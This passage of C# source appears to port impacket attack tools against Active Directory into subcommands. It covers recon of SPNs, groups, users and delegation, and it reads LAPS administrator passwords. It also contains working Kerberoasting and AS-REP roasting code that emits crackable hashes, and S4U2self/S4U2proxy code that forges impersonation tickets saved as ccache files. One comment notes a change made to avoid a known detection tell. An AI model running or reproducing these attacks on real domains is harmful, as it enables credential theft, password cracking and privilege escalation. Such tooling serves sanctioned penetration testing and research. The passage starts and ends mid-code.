        }

        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";
        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        if (!explicitBase)
            baseDn = ldap.DefaultNamingContext ?? baseDn;

        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) filter {filterText}");
        Console.WriteLine();
        foreach (SearchEntry e in entries)
        {
            Console.WriteLine($"dn: {e.ObjectName}");
            foreach (SearchAttribute a in e.Attributes)
            {
                foreach (byte[] v in a.Values)
                {
                    // Print printable values as text; otherwise hex (SIDs, GUIDs, SDs).
                    bool printable = v.Length > 0 && Array.TrueForAll(v, b => b >= 0x09 && b != 0x7f && (b >= 0x20 || b is 0x09 or 0x0a or 0x0d));
                    string shown = printable ? System.Text.Encoding.UTF8.GetString(v) : "0x" + Convert.ToHexString(v);
                    Console.WriteLine($"    {a.Type}: {shown}");
                }
            }
            Console.WriteLine();
        }

        Console.WriteLine($"{entries.Count} entr{(entries.Count == 1 ? "y" : "ies")}.");
        return 0;
    }

    case "get-adspns":
    {
        // LDAP-search a DC for accounts that carry a servicePrincipalName — the target-selection
        // step of GetUserSPNs (Kerberoast candidates). Read-only recon; no divergence.
        const string gsUsage = "usage: get-adspns <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, gsUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(gsUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        // Accounts with an SPN (excluding plain computer objects), as GetUserSPNs selects them.
        LdapFilter filter = LdapFilter.AllOf(
            LdapFilter.Equal("objectClass", "user"),
            LdapFilter.PresentOf("servicePrincipalName"));
        string[] attrs = { "sAMAccountName", "servicePrincipalName", "memberOf" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for accounts with servicePrincipalName (GetUserSPNs target set)");
        Console.WriteLine();
        int total = 0;
        foreach (SearchEntry e in entries)
        {
            SearchAttribute? spns = e.Attributes.FirstOrDefault(a => a.Type == "servicePrincipalName");
            if (spns is null || spns.Values.Count == 0) continue;
            Console.WriteLine($"{e.Get("sAMAccountName")}:");
            foreach (byte[] v in spns.Values)
            {
                Console.WriteLine($"    {System.Text.Encoding.UTF8.GetString(v)}");
                total++;
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} account(s), {total} SPN(s).");
        return 0;
    }

    case "get-adgroups":
    {
        // LDAP-search a DC for group objects and print sAMAccountName / scope+type / member count /
        // description. Read-only recon over the default NTLM sign+seal bind; no divergence.
        const string ggUsage = "usage: get-adgroups <domain-fqdn/user[:password]@host> [port]   (e.g. lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1)";
        Creds _c = Creds.ResolveOrExit(args, 1, ggUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(ggUsage); return 2; }
        int port = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 389;

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        LdapFilter filter = LdapFilter.Equal("objectCategory", "group");
        string[] attrs = { "sAMAccountName", "groupType", "description", "member" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        static string GroupTypeText(string raw)
        {
            if (!int.TryParse(raw, out int gt)) return raw;
            uint g = unchecked((uint)gt);
            string kind = (g & 0x80000000) != 0 ? "Security" : "Distribution";
            string scope = (g & 0x2) != 0 ? "Global" : (g & 0x4) != 0 ? "DomainLocal" : (g & 0x8) != 0 ? "Universal" : "?";
            return $"{scope} {kind}";
        }

        Console.WriteLine($"Querying {host} ({baseDn}) for group objects");
        Console.WriteLine();
        Console.WriteLine($"{"SAM AcctName",-28} {"Type",-22} {"Members",-8} Description");
        Console.WriteLine($"{new string('-', 28)} {new string('-', 22)} {new string('-', 8)} {new string('-', 20)}");
        foreach (SearchEntry e in entries)
        {
            int members = e.Attributes.FirstOrDefault(a => a.Type == "member")?.Values.Count ?? 0;
            Console.WriteLine($"{e.Get("sAMAccountName"),-28} {GroupTypeText(e.Get("groupType")),-22} {members,-8} {e.Get("description")}");
        }

        Console.WriteLine();
        Console.WriteLine($"{entries.Count} group object(s).");
        return 0;
    }

    case "get-adusers":
    {
        // GetADUsers.py: LDAP-search a DC for user accounts and print
        // Name / Email / PasswordLastSet / LastLogon. Default filter mirrors impacket
        // (enabled users with a mailbox); pass "all" for every user object.
        const string adUsage = "usage: get-adusers <domain-fqdn/user[:password]@host> [all] [port]   (domain must be the DNS FQDN, e.g. lab.local)";
        Creds au = Creds.ResolveOrExit(args, 1, adUsage);
        string host = au.Host;
        string domainFqdn = au.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn))
        {
            Console.Error.WriteLine(adUsage);
            Console.Error.WriteLine("  e.g. get-adusers lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1 all");
            return 2;
        }

        bool all = false;
        int port = 389;
        foreach (string a in args.Skip(au.NextIndex))
        {
            if (string.Equals(a, "all", StringComparison.OrdinalIgnoreCase)) all = true;
            else if (int.TryParse(a, out int p)) port = p;
        }

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = au.User.Contains('@') ? au.User : $"{au.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, au.PasswordOrEmpty, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        // Default: enabled users that have a mailbox, like impacket
        // (!(userAccountControl:1.2.840.113556.1.4.803:=2)) is "ACCOUNTDISABLE bit not set".
        const int UF_ACCOUNTDISABLE = 2;
        LdapFilter filter = all
            ? LdapFilter.AllOf(LdapFilter.PresentOf("sAMAccountName"), LdapFilter.Equal("objectCategory", "user"))
            : LdapFilter.AllOf(
                LdapFilter.PresentOf("sAMAccountName"),
                LdapFilter.PresentOf("mail"),
                LdapFilter.Negate(LdapFilter.Extensible(
                    "1.2.840.113556.1.4.803", "userAccountControl", UF_ACCOUNTDISABLE.ToString())));
        string[] attrs = { "sAMAccountName", "pwdLastSet", "mail", "lastLogon" };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        static string FileTime(string raw)
        {
            if (!long.TryParse(raw, out long ft) || ft == 0) return "<never>";
            try { return DateTime.FromFileTimeUtc(ft).ToString("yyyy-MM-dd HH:mm:ss"); }
            catch { return "<never>"; }
        }

        Console.WriteLine($"Querying {host} ({baseDn}) for user objects (GetADUsers.py{(all ? " -all" : string.Empty)})");
        Console.WriteLine();
        Console.WriteLine($"{"Name",-20} {"Email",-28} {"PasswordLastSet",-19} {"LastLogon",-19}");
        Console.WriteLine($"{new string('-', 20)} {new string('-', 28)} {new string('-', 19)} {new string('-', 19)}");
        int shown = 0;
        foreach (SearchEntry e in entries)
        {
            string sam = e.Get("sAMAccountName");
            if (sam.EndsWith('$')) continue; // skip machine accounts, like impacket
            shown++;
            Console.WriteLine($"{sam,-20} {e.Get("mail"),-28} " +
                $"{FileTime(e.Get("pwdLastSet")),-19} {FileTime(e.Get("lastLogon")),-19}");
        }

        Console.WriteLine();
        Console.WriteLine($"{shown} user account(s).");
        return 0;
    }

    case "find-delegation":
    {
        // findDelegation.py: LDAP-search a DC for accounts configured with Kerberos delegation —
        // the four flavours an attacker hunts for. Reuses the LDAP search path (simple bind on the
        // lab). The search FILTER is the behaviour (the recon action), so it stays faithful to
        // impacket; it is not a tool-invented payload string to diverge.
        //   Unconstrained                     : userAccountControl & 0x80000  (TRUSTED_FOR_DELEGATION)
        //   Constrained w/ Protocol Transition: userAccountControl & 0x1000000 (TRUSTED_TO_AUTH...)
        //   Constrained                       : msDS-AllowedToDelegateTo present
        //   Resource-Based Constrained        : msDS-AllowedToActOnBehalfOfOtherIdentity present
        const string fdUsage = "usage: find-delegation <domain-fqdn/user[:password]@host> [target-user] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, fdUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(fdUsage); return 2; }
        string? targetUser = null;
        int port = 389;
        foreach (string a in args.Skip(_c.NextIndex))
        {
            if (int.TryParse(a, out int p)) port = p;
            else targetUser = a;
        }

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        const int UF_ACCOUNTDISABLE = 2;
        const int UF_TRUSTED_FOR_DELEGATION = 0x80000;                 // 524288  (unconstrained)
        const int UF_TRUSTED_TO_AUTH_FOR_DELEGATION = 0x1000000;       // 16777216 (constrained + protocol transition)
        const string LdapMatchingRuleBit = "1.2.840.113556.1.4.803";
        const string RbcdAttr = "msDS-AllowedToActOnBehalfOfOtherIdentity";
        const string AllowedToDelegateTo = "msDS-AllowedToDelegateTo";

        var delegationCriteria = new List<LdapFilter>
        {
            LdapFilter.Extensible(LdapMatchingRuleBit, "userAccountControl", UF_TRUSTED_FOR_DELEGATION.ToString()),
            LdapFilter.Extensible(LdapMatchingRuleBit, "userAccountControl", UF_TRUSTED_TO_AUTH_FOR_DELEGATION.ToString()),
            LdapFilter.PresentOf(AllowedToDelegateTo),
            LdapFilter.PresentOf(RbcdAttr),
        };
        var conj = new List<LdapFilter>
        {
            LdapFilter.AnyOf(delegationCriteria.ToArray()),
            LdapFilter.Negate(LdapFilter.Extensible(LdapMatchingRuleBit, "userAccountControl", UF_ACCOUNTDISABLE.ToString())),
        };
        if (targetUser is not null)
        {
            conj.Add(LdapFilter.Equal("sAMAccountName", targetUser));
        }

        string[] attrs =
        {
            "sAMAccountName", "pwdLastSet", "userAccountControl", "objectCategory",
            RbcdAttr, AllowedToDelegateTo,
        };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, LdapFilter.AllOf(conj.ToArray()), attrs, pageSize: 1000);

        // Resolve a SID to an account name (for the RBCD principals), like impacket's follow-up search.
        string ResolveName(string sidString)
        {
            try
            {
                IReadOnlyList<SearchEntry> r = ldap.Search(baseDn,
                    LdapFilter.EqualRaw("objectSid", LdapSid.FromCanonical(sidString)), new[] { "sAMAccountName" });
                string n = r.Count > 0 ? r[0].Get("sAMAccountName") : string.Empty;
                return string.IsNullOrEmpty(n) ? sidString : n;
            }
            catch { return sidString; }
        }

        Console.WriteLine($"Querying {host} ({baseDn}) for delegation (findDelegation.py)");
        Console.WriteLine();
        Console.WriteLine($"{"AccountName",-22} {"Type",-9} {"DelegationType",-34} DelegationRightsTo");
        Console.WriteLine($"{new string('-', 22)} {new string('-', 9)} {new string('-', 34)} {new string('-', 24)}");

        int found = 0;
        foreach (SearchEntry e in entries)
        {
            string sam = e.Get("sAMAccountName");
            if (string.IsNullOrEmpty(sam)) continue;
            _ = int.TryParse(e.Get("userAccountControl"), out int uac);
            string type = e.Get("objectCategory").Contains("Computer", StringComparison.OrdinalIgnoreCase) ? "Computer" : "User";

            var rows = new List<(string Delegation, string RightsTo)>();
            if ((uac & UF_TRUSTED_FOR_DELEGATION) != 0)
            {
                rows.Add(("Unconstrained", "N/A"));
            }

            // Constrained (with or without protocol transition): one row per target SPN.
            SearchAttribute? toDelegate = e.Attributes.FirstOrDefault(a =>
                string.Equals(a.Type, AllowedToDelegateTo, StringComparison.OrdinalIgnoreCase));
            if (toDelegate is not null && toDelegate.Values.Count > 0)
            {
                string kind = (uac & UF_TRUSTED_TO_AUTH_FOR_DELEGATION) != 0
                    ? "Constrained w/ Protocol Transition"
                    : "Constrained";
                foreach (byte[] v in toDelegate.Values)
                {
                    rows.Add((kind, System.Text.Encoding.UTF8.GetString(v)));
                }
            }

            // Resource-Based Constrained: list each allowed principal from the SD's DACL.
            byte[]? rbcd = e.GetRaw(RbcdAttr);
            if (rbcd is { Length: > 0 })
            {
                foreach (NtAce ace in NtSecurityDescriptor.Parse(rbcd).Dacl?.Aces ?? new List<NtAce>())
                {
                    string s = LdapSid.ToCanonical(ace.Sid);
                    rows.Add(("Resource-Based Constrained", $"{ResolveName(s)} ({s})"));
                }
            }

            if (rows.Count == 0) continue;
            found++;
            foreach ((string delegation, string rightsTo) in rows)
            {
                Console.WriteLine($"{sam,-22} {type,-9} {delegation,-34} {rightsTo}");
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{found} account(s) with delegation configured.");
        return 0;
    }

    case "get-laps":
    {
        // GetLAPSPassword.py: LDAP-search a DC for computer objects carrying a LAPS password
        // attribute and print it. Filter (&(objectCategory=computer)(|(msLAPS-EncryptedPassword=*)
        // (ms-MCS-AdmPwd=*)(msLAPS-Password=*))). ms-Mcs-AdmPwd (LAPS v1) and msLAPS-Password
        // (Windows LAPS cleartext JSON) are read directly; msLAPS-EncryptedPassword (DPAPI-NG) is
        // observed but not decrypted (deferred). Reading LAPS is an ACL/privilege signal.
        const string glUsage = "usage: get-laps <domain-fqdn/user[:password]@host> [computer] [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, glUsage);
        string host = _c.Host, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(glUsage); return 2; }
        string? targetComputer = null;
        int port = 389;
        foreach (string a in args.Skip(_c.NextIndex))
        {
            if (int.TryParse(a, out int p)) port = p;
            else targetComputer = a;
        }

        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = _c.User.Contains('@') ? _c.User : $"{_c.User}@{domainFqdn}";

        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, port, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        // (&(objectCategory=computer)(|(msLAPS-EncryptedPassword=*)(ms-MCS-AdmPwd=*)(msLAPS-Password=*))[(name=…)])
        var conj = new List<LdapFilter>
        {
            LdapFilter.Equal("objectCategory", "computer"),
            LdapFilter.AnyOf(
                LdapFilter.PresentOf("msLAPS-EncryptedPassword"),
                LdapFilter.PresentOf("ms-MCS-AdmPwd"),
                LdapFilter.PresentOf("msLAPS-Password")),
        };
        if (targetComputer is not null)
        {
            conj.Add(LdapFilter.Equal("name", targetComputer));
        }

        LdapFilter filter = LdapFilter.AllOf(conj.ToArray());
        string[] attrs =
        {
            "msLAPS-EncryptedPassword", "msLAPS-PasswordExpirationTime", "msLAPS-Password",
            "sAMAccountName", "ms-Mcs-AdmPwdExpirationTime", "ms-MCS-AdmPwd",
        };
        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, filter, attrs, pageSize: 1000);

        static string FileTime(string raw)
        {
            if (!long.TryParse(raw, out long ft) || ft == 0) return "N/A";
            try { return DateTime.FromFileTimeUtc(ft).ToString("yyyy-MM-dd HH:mm:ss"); }
            catch { return "N/A"; }
        }

        Console.WriteLine($"Querying {host} ({baseDn}) for LAPS passwords (GetLAPSPassword.py)");
        Console.WriteLine();
        Console.WriteLine($"{"Host",-18} {"LAPS Username",-18} {"LAPS Password",-26} {"Expiration",-19} LAPSv2");
        Console.WriteLine($"{new string('-', 18)} {new string('-', 18)} {new string('-', 26)} {new string('-', 19)} ------");

        int found = 0;
        foreach (SearchEntry e in entries)
        {
            string hostName = e.Get("sAMAccountName");
            string? lapsUser = null, lapsPass = null, note = null;
            bool v2 = false;

            string v1 = e.Get("ms-MCS-AdmPwd");
            string winCleartext = e.Get("msLAPS-Password");
            string encrypted = e.Get("msLAPS-EncryptedPassword");

            if (!string.IsNullOrEmpty(v1))
            {
                lapsPass = v1; // LAPS v1 stores the password in cleartext
            }
            else if (!string.IsNullOrEmpty(winCleartext))
            {
                v2 = true;
                (lapsUser, lapsPass) = LapsPassword.ParseWindowsLapsCleartext(winCleartext);
            }
            else if (!string.IsNullOrEmpty(encrypted))
            {
                v2 = true;
                note = $"<encrypted (DPAPI-NG), {encrypted.Length} bytes — decryption not ported>";
                lapsPass = note;
            }

            string exp = FileTime(string.IsNullOrEmpty(e.Get("ms-Mcs-AdmPwdExpirationTime"))
                ? e.Get("msLAPS-PasswordExpirationTime")
                : e.Get("ms-Mcs-AdmPwdExpirationTime"));

            if (lapsPass is null)
            {
                continue;
            }

            found++;
            Console.WriteLine($"{hostName,-18} {lapsUser ?? "N/A",-18} {lapsPass,-26} {exp,-19} {v2}");
        }

        Console.WriteLine();
        Console.WriteLine(found == 0
            ? "No LAPS passwords returned (no LAPS attributes populated / not readable)."
            : $"{found} LAPS password(s).");
        return 0;
    }

    case "get-userspns":
    {
        // GetUserSPNs.py (Kerberoasting): LDAP-search for accounts with a servicePrincipalName,
        // then request a service ticket (TGS) for each SPN using our TGT. The service ticket's
        // enc-part is encrypted with the service account's key -> a crackable $krb5tgs$ hash.
        const string guUsage = "usage: get-userspns <domain-fqdn/user[:password]@host> [target-user] [aes] [port]\n  'aes' requests AES-256 service tickets ($krb5tgs$18) instead of the default RC4 ($krb5tgs$23) downgrade";
        Creds _c = Creds.ResolveOrExit(args, 1, guUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(guUsage); return 2; }
        string? targetUser = null;
        int ldapPort = 389;
        int roastEtype = Krb5Constants.Rc4Hmac; // classic Kerberoast default (hashcat 13100)
        foreach (string a in args.Skip(_c.NextIndex))
        {
            if (int.TryParse(a, out int p)) ldapPort = p;
            else if (a.Equals("aes", StringComparison.OrdinalIgnoreCase)) roastEtype = Krb5Constants.Aes256CtsHmacSha1;
            else if (a.Equals("aes128", StringComparison.OrdinalIgnoreCase)) roastEtype = Krb5Constants.Aes128CtsHmacSha1;
            else targetUser = a;
        }

        string realm = domainFqdn.ToUpperInvariant();
        string baseDn = "dc=" + domainFqdn.Replace(".", ",dc=");
        string bindName = user.Contains('@') ? user : $"{user}@{domainFqdn}";
        // Labels the etype we REQUEST in the TGS req-body; the ticket's actual etype (shown in the
        // $krb5tgs$<etype>$ hash) is the service account's key etype and can differ (an AES-only
        // account yields $krb5tgs$18 even under the RC4 downgrade request).
        string etypeLabel = roastEtype switch
        {
            Krb5Constants.Aes256CtsHmacSha1 => "requesting AES-256 (etype 18)",
            Krb5Constants.Aes128CtsHmacSha1 => "requesting AES-128 (etype 17)",
            _ => "requesting RC4 (etype 23 downgrade)",
        };

        // Explicit-SPN mode: when the target token is itself an SPN (contains '/'), roast it directly
        // without LDAP discovery — useful on hosts where the roastable account isn't an objectCategory
        // person (e.g. a machine/krbtgt SPN) or when the SPN is already known.
        if (targetUser is not null && targetUser.Contains('/'))
        {
            Tgt directTgt;
            try
            {
                directTgt = KerberosClient.GetTgt(host, realm, user, password);
            }
            catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
            {
                Console.Error.WriteLine($"[-] Could not get a TGT: {ex.Message}");
                return 1;
            }

            Console.WriteLine($"Roasting SPN {targetUser} via KDC {host}:88 (GetUserSPNs.py, {etypeLabel})");
            try
            {
                Console.WriteLine(KerberosClient.Kerberoast(host, directTgt, targetUser, targetUser, serviceEtype: roastEtype));
                return 0;
            }
            catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
            {
                Console.Error.WriteLine($"[-] {targetUser}: {ex.Message}");
                return 1;
            }
        }

        // 1. LDAP-discover SPN accounts (enabled users with a servicePrincipalName).
        const int UF_ACCOUNTDISABLE = 0x000002;
        using LdapConnection ldap = LdapAuth.ConnectAndBind(host, ldapPort, bindName, password, domainFqdn, out LdapBindResponse bind);
        if (!bind.Success)
        {
            Console.Error.WriteLine($"Bind failed (result {bind.ResultCode}): {bind.DiagnosticMessage}");
            return 1;
        }

        baseDn = ldap.DefaultNamingContext ?? baseDn;

        var conj = new List<LdapFilter>
        {
            LdapFilter.PresentOf("servicePrincipalName"),
            LdapFilter.Negate(LdapFilter.Extensible("1.2.840.113556.1.4.803", "userAccountControl", UF_ACCOUNTDISABLE.ToString())),
            LdapFilter.Equal("objectCategory", "person"),
        };
        if (targetUser is not null)
        {
            conj.Add(LdapFilter.Equal("sAMAccountName", targetUser));
        }

        IReadOnlyList<SearchEntry> entries = ldap.Search(baseDn, LdapFilter.AllOf(conj.ToArray()),
            new[] { "servicePrincipalName", "sAMAccountName" }, pageSize: 1000);

        Console.WriteLine($"Querying {host} ({baseDn}) for accounts with an SPN (GetUserSPNs.py, {etypeLabel})");
        Console.WriteLine();
        if (entries.Count == 0)
        {
            Console.WriteLine("No SPN accounts found.");
            return 0;
        }

        // 2. Get a TGT with the supplied credentials (used to authenticate each TGS-REQ).
        Tgt tgt;
        try
        {
            tgt = KerberosClient.GetTgt(host, realm, user, password);
        }
        catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
        {
            Console.Error.WriteLine($"[-] Could not get a TGT: {ex.Message}");
            return 1;
        }

        // 3. Request a service ticket per SPN and print the roast hash.
        int roasted = 0;
        foreach (SearchEntry e in entries)
        {
            string sam = e.Get("sAMAccountName");
            foreach (SearchAttribute attr in e.Attributes)
            {
                if (!string.Equals(attr.Type, "servicePrincipalName", StringComparison.OrdinalIgnoreCase))
                {
                    continue;
                }

                foreach (byte[] v in attr.Values)
                {
                    string spn = System.Text.Encoding.UTF8.GetString(v);
                    try
                    {
                        Console.WriteLine(KerberosClient.Kerberoast(host, tgt, spn, sam, serviceEtype: roastEtype));
                        roasted++;
                    }
                    catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
                    {
                        Console.Error.WriteLine($"[-] {sam} ({spn}): {ex.Message}");
                    }
                }
            }
        }

        Console.WriteLine();
        Console.WriteLine($"{roasted} service ticket(s) roasted.");
        return 0;
    }

    case "kerb-tgt":
    {
        // getTGT.py (core path): request a TGT via an RC4-HMAC PA-ENC-TIMESTAMP AS exchange.
        // Proves the full Kerberos pre-auth + crypto chain: the AS-REP enc-part decrypts with the
        // client key and yields the TGT session key. This is the foundation the TGS examples
        // (GetUserSPNs, getST) build on.
        const string ktUsage = "usage: kerb-tgt <domain-fqdn/user[:password]@host> [port]";
        Creds _c = Creds.ResolveOrExit(args, 1, ktUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, realm = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(realm)) { Console.Error.WriteLine(ktUsage); return 2; }
        int kdcPort = args.Length > _c.NextIndex ? int.Parse(args[_c.NextIndex]) : 88;

        try
        {
            Tgt tgt = KerberosClient.GetTgt(host, realm, user, password, kdcPort);
            string etypeName = tgt.SessionKeyEtype switch
            {
                18 => "AES256-CTS-HMAC-SHA1-96",
                17 => "AES128-CTS-HMAC-SHA1-96",
                23 => "RC4-HMAC",
                _ => $"etype {tgt.SessionKeyEtype}",
            };
            Console.WriteLine($"TGT obtained for {tgt.User}@{tgt.Realm} (getTGT.py, {etypeName} pre-auth)");
            Console.WriteLine($"  Service:      {tgt.ServiceName}");
            Console.WriteLine($"  Session key:  etype {tgt.SessionKeyEtype}, {tgt.SessionKey.Length} bytes" +
                $" ({Convert.ToHexString(tgt.SessionKey).ToLowerInvariant()})");
            Console.WriteLine($"  Ticket:       {tgt.Ticket.Length} bytes (encrypted with the krbtgt key)");
            Console.WriteLine($"  Ends:         {(tgt.EndTime is { } e ? e.ToString("yyyy-MM-dd HH:mm:ss 'UTC'") : "unknown")}");
            if (GlobalOptions.SaveCcachePath is { } ccPath)
            {
                File.WriteAllBytes(ccPath, CCache.Build(tgt.User, tgt.Realm, new[] { CCache.FromTgt(tgt) }));
                Console.WriteLine($"  Saved ccache: {ccPath} (set KRB5CCNAME to it, or pass -ccache, for -k)");
            }

            return 0;
        }
        catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
        {
            Console.Error.WriteLine($"[-] {ex.Message}");
            return 1;
        }
    }

    case "get-st":
    {
        // getST.py (S4U / constrained delegation): a service account requests a ticket to itself on
        // behalf of a user (S4U2self: PA-FOR-USER), then uses it as an additional-ticket to get a
        // ticket to <target-spn> as that user (S4U2proxy). This is the abuse of the delegation that
        // find-delegation enumerates; the point here is to put that S4U exchange on the wire.
        const string stUsage = "usage: get-st <domain-fqdn/service-user[:password]@dc-host> <impersonate> <target-spn> [port]\n  e.g. get-st lab.local/websvc:'Pass123!'@vm.lab.local Administrator cifs/target.lab.local";
        Creds _c = Creds.ResolveOrExit(args, 1, stUsage);
        string host = _c.Host, user = _c.User, password = _c.PasswordOrEmpty, realm = _c.DomainOrEmpty;
        int si = _c.NextIndex;
        if (string.IsNullOrEmpty(realm) || si + 1 >= args.Length) { Console.Error.WriteLine(stUsage); return 2; }
        string impersonate = args[si++];
        string targetSpn = args[si++];
        int kdcPort = args.Length > si ? int.Parse(args[si]) : 88;

        try
        {
            Tgt tgt = KerberosClient.GetTgt(host, realm, user, password, kdcPort);
            Console.WriteLine($"[*] TGT for {tgt.User}@{tgt.Realm} (etype {tgt.SessionKeyEtype})");

            byte[] selfTicket = KerberosClient.GetS4u2SelfTicket(host, tgt, impersonate, kdcPort);
            Console.WriteLine($"[*] S4U2self: ticket to self as '{impersonate}' ({selfTicket.Length} bytes) via PA-FOR-USER");

            ServiceTicket st = KerberosClient.GetS4u2ProxyTicket(host, tgt, selfTicket, targetSpn, impersonate, kdcPort);
            Console.WriteLine($"[+] S4U2proxy: service ticket for '{targetSpn}' impersonating '{impersonate}'");
            Console.WriteLine($"    Ticket:      {st.Ticket.Length} bytes (encrypted with the target service key)");
            Console.WriteLine($"    Session key: etype {st.SessionKeyEtype}, {st.SessionKey.Length} bytes" +
                $" ({Convert.ToHexString(st.SessionKey).ToLowerInvariant()})");
            if (GlobalOptions.SaveCcachePath is { } ccPath)
            {
                File.WriteAllBytes(ccPath, CCache.Build(impersonate, realm.ToUpperInvariant(), new[] { CCache.FromServiceTicket(st) }));
                Console.WriteLine($"    Saved ccache: {ccPath} (usable as '{impersonate}' against {targetSpn})");
            }

            return 0;
        }
        catch (Exception ex) when (ex is InvalidOperationException or InvalidDataException)
        {
            Console.Error.WriteLine($"[-] {ex.Message}");
            return 1;
        }
    }

    case "get-npusers":
    {
        // GetNPUsers.py (AS-REP roasting): find accounts with "do not require Kerberos
        // pre-authentication" (UF_DONT_REQUIRE_PREAUTH) and request an AS-REP for each — a DC
        // returns the TGT enc-part encrypted with the account's key, i.e. a crackable hash.
        // With a target user, roast just that one; otherwise LDAP-search for roastable accounts.
        const string npUsage = "usage: get-npusers <domain-fqdn/[user[:password]]@host> [target-user] [port]\n  e.g. get-npusers lab.local/Administrator:'LabAdm1n!Pass'@127.0.0.1\n       get-npusers lab.local/@127.0.0.1 roastme   # roast a single known user, no bind";
        Creds _c = Creds.ResolveOrExit(args, 1, npUsage, allowEmptyUser: true);
        string host = _c.Host, bindUser = _c.User, bindPassword = _c.PasswordOrEmpty, domainFqdn = _c.DomainOrEmpty;
        if (string.IsNullOrEmpty(domainFqdn)) { Console.Error.WriteLine(npUsage); return 2; }
        string? targetUser = null;
        int ldapPort = 389;
        foreach (string a in args.Skip(_c.NextIndex))
        {
            if (int.TryParse(a, out int p)) ldapPort = p;
            else targetUser = a;
        }

        string realm = domainFqdn.ToUpperInvariant();

        // Roast one account: AS-REQ (RC4, falling back to AES) -> AS-REP hash or a KRB-ERROR reason.
        static void Roast(string kdcHost, string realm, string account)
        {
            uint nonce = (uint)(Random.Shared.Next() & 0x7FFFFFFF);
            DateTimeOffset till = KerberosClient.WindowsForeverTill; // Windows far-future sentinel, not now+1day (impacket's tell)

            byte[] reply = KerberosTcpClient.SendReceive(kdcHost, AsReq.Build(realm, account, nonce, till));
            KerberosResponse resp = KerberosResponse.Parse(reply);

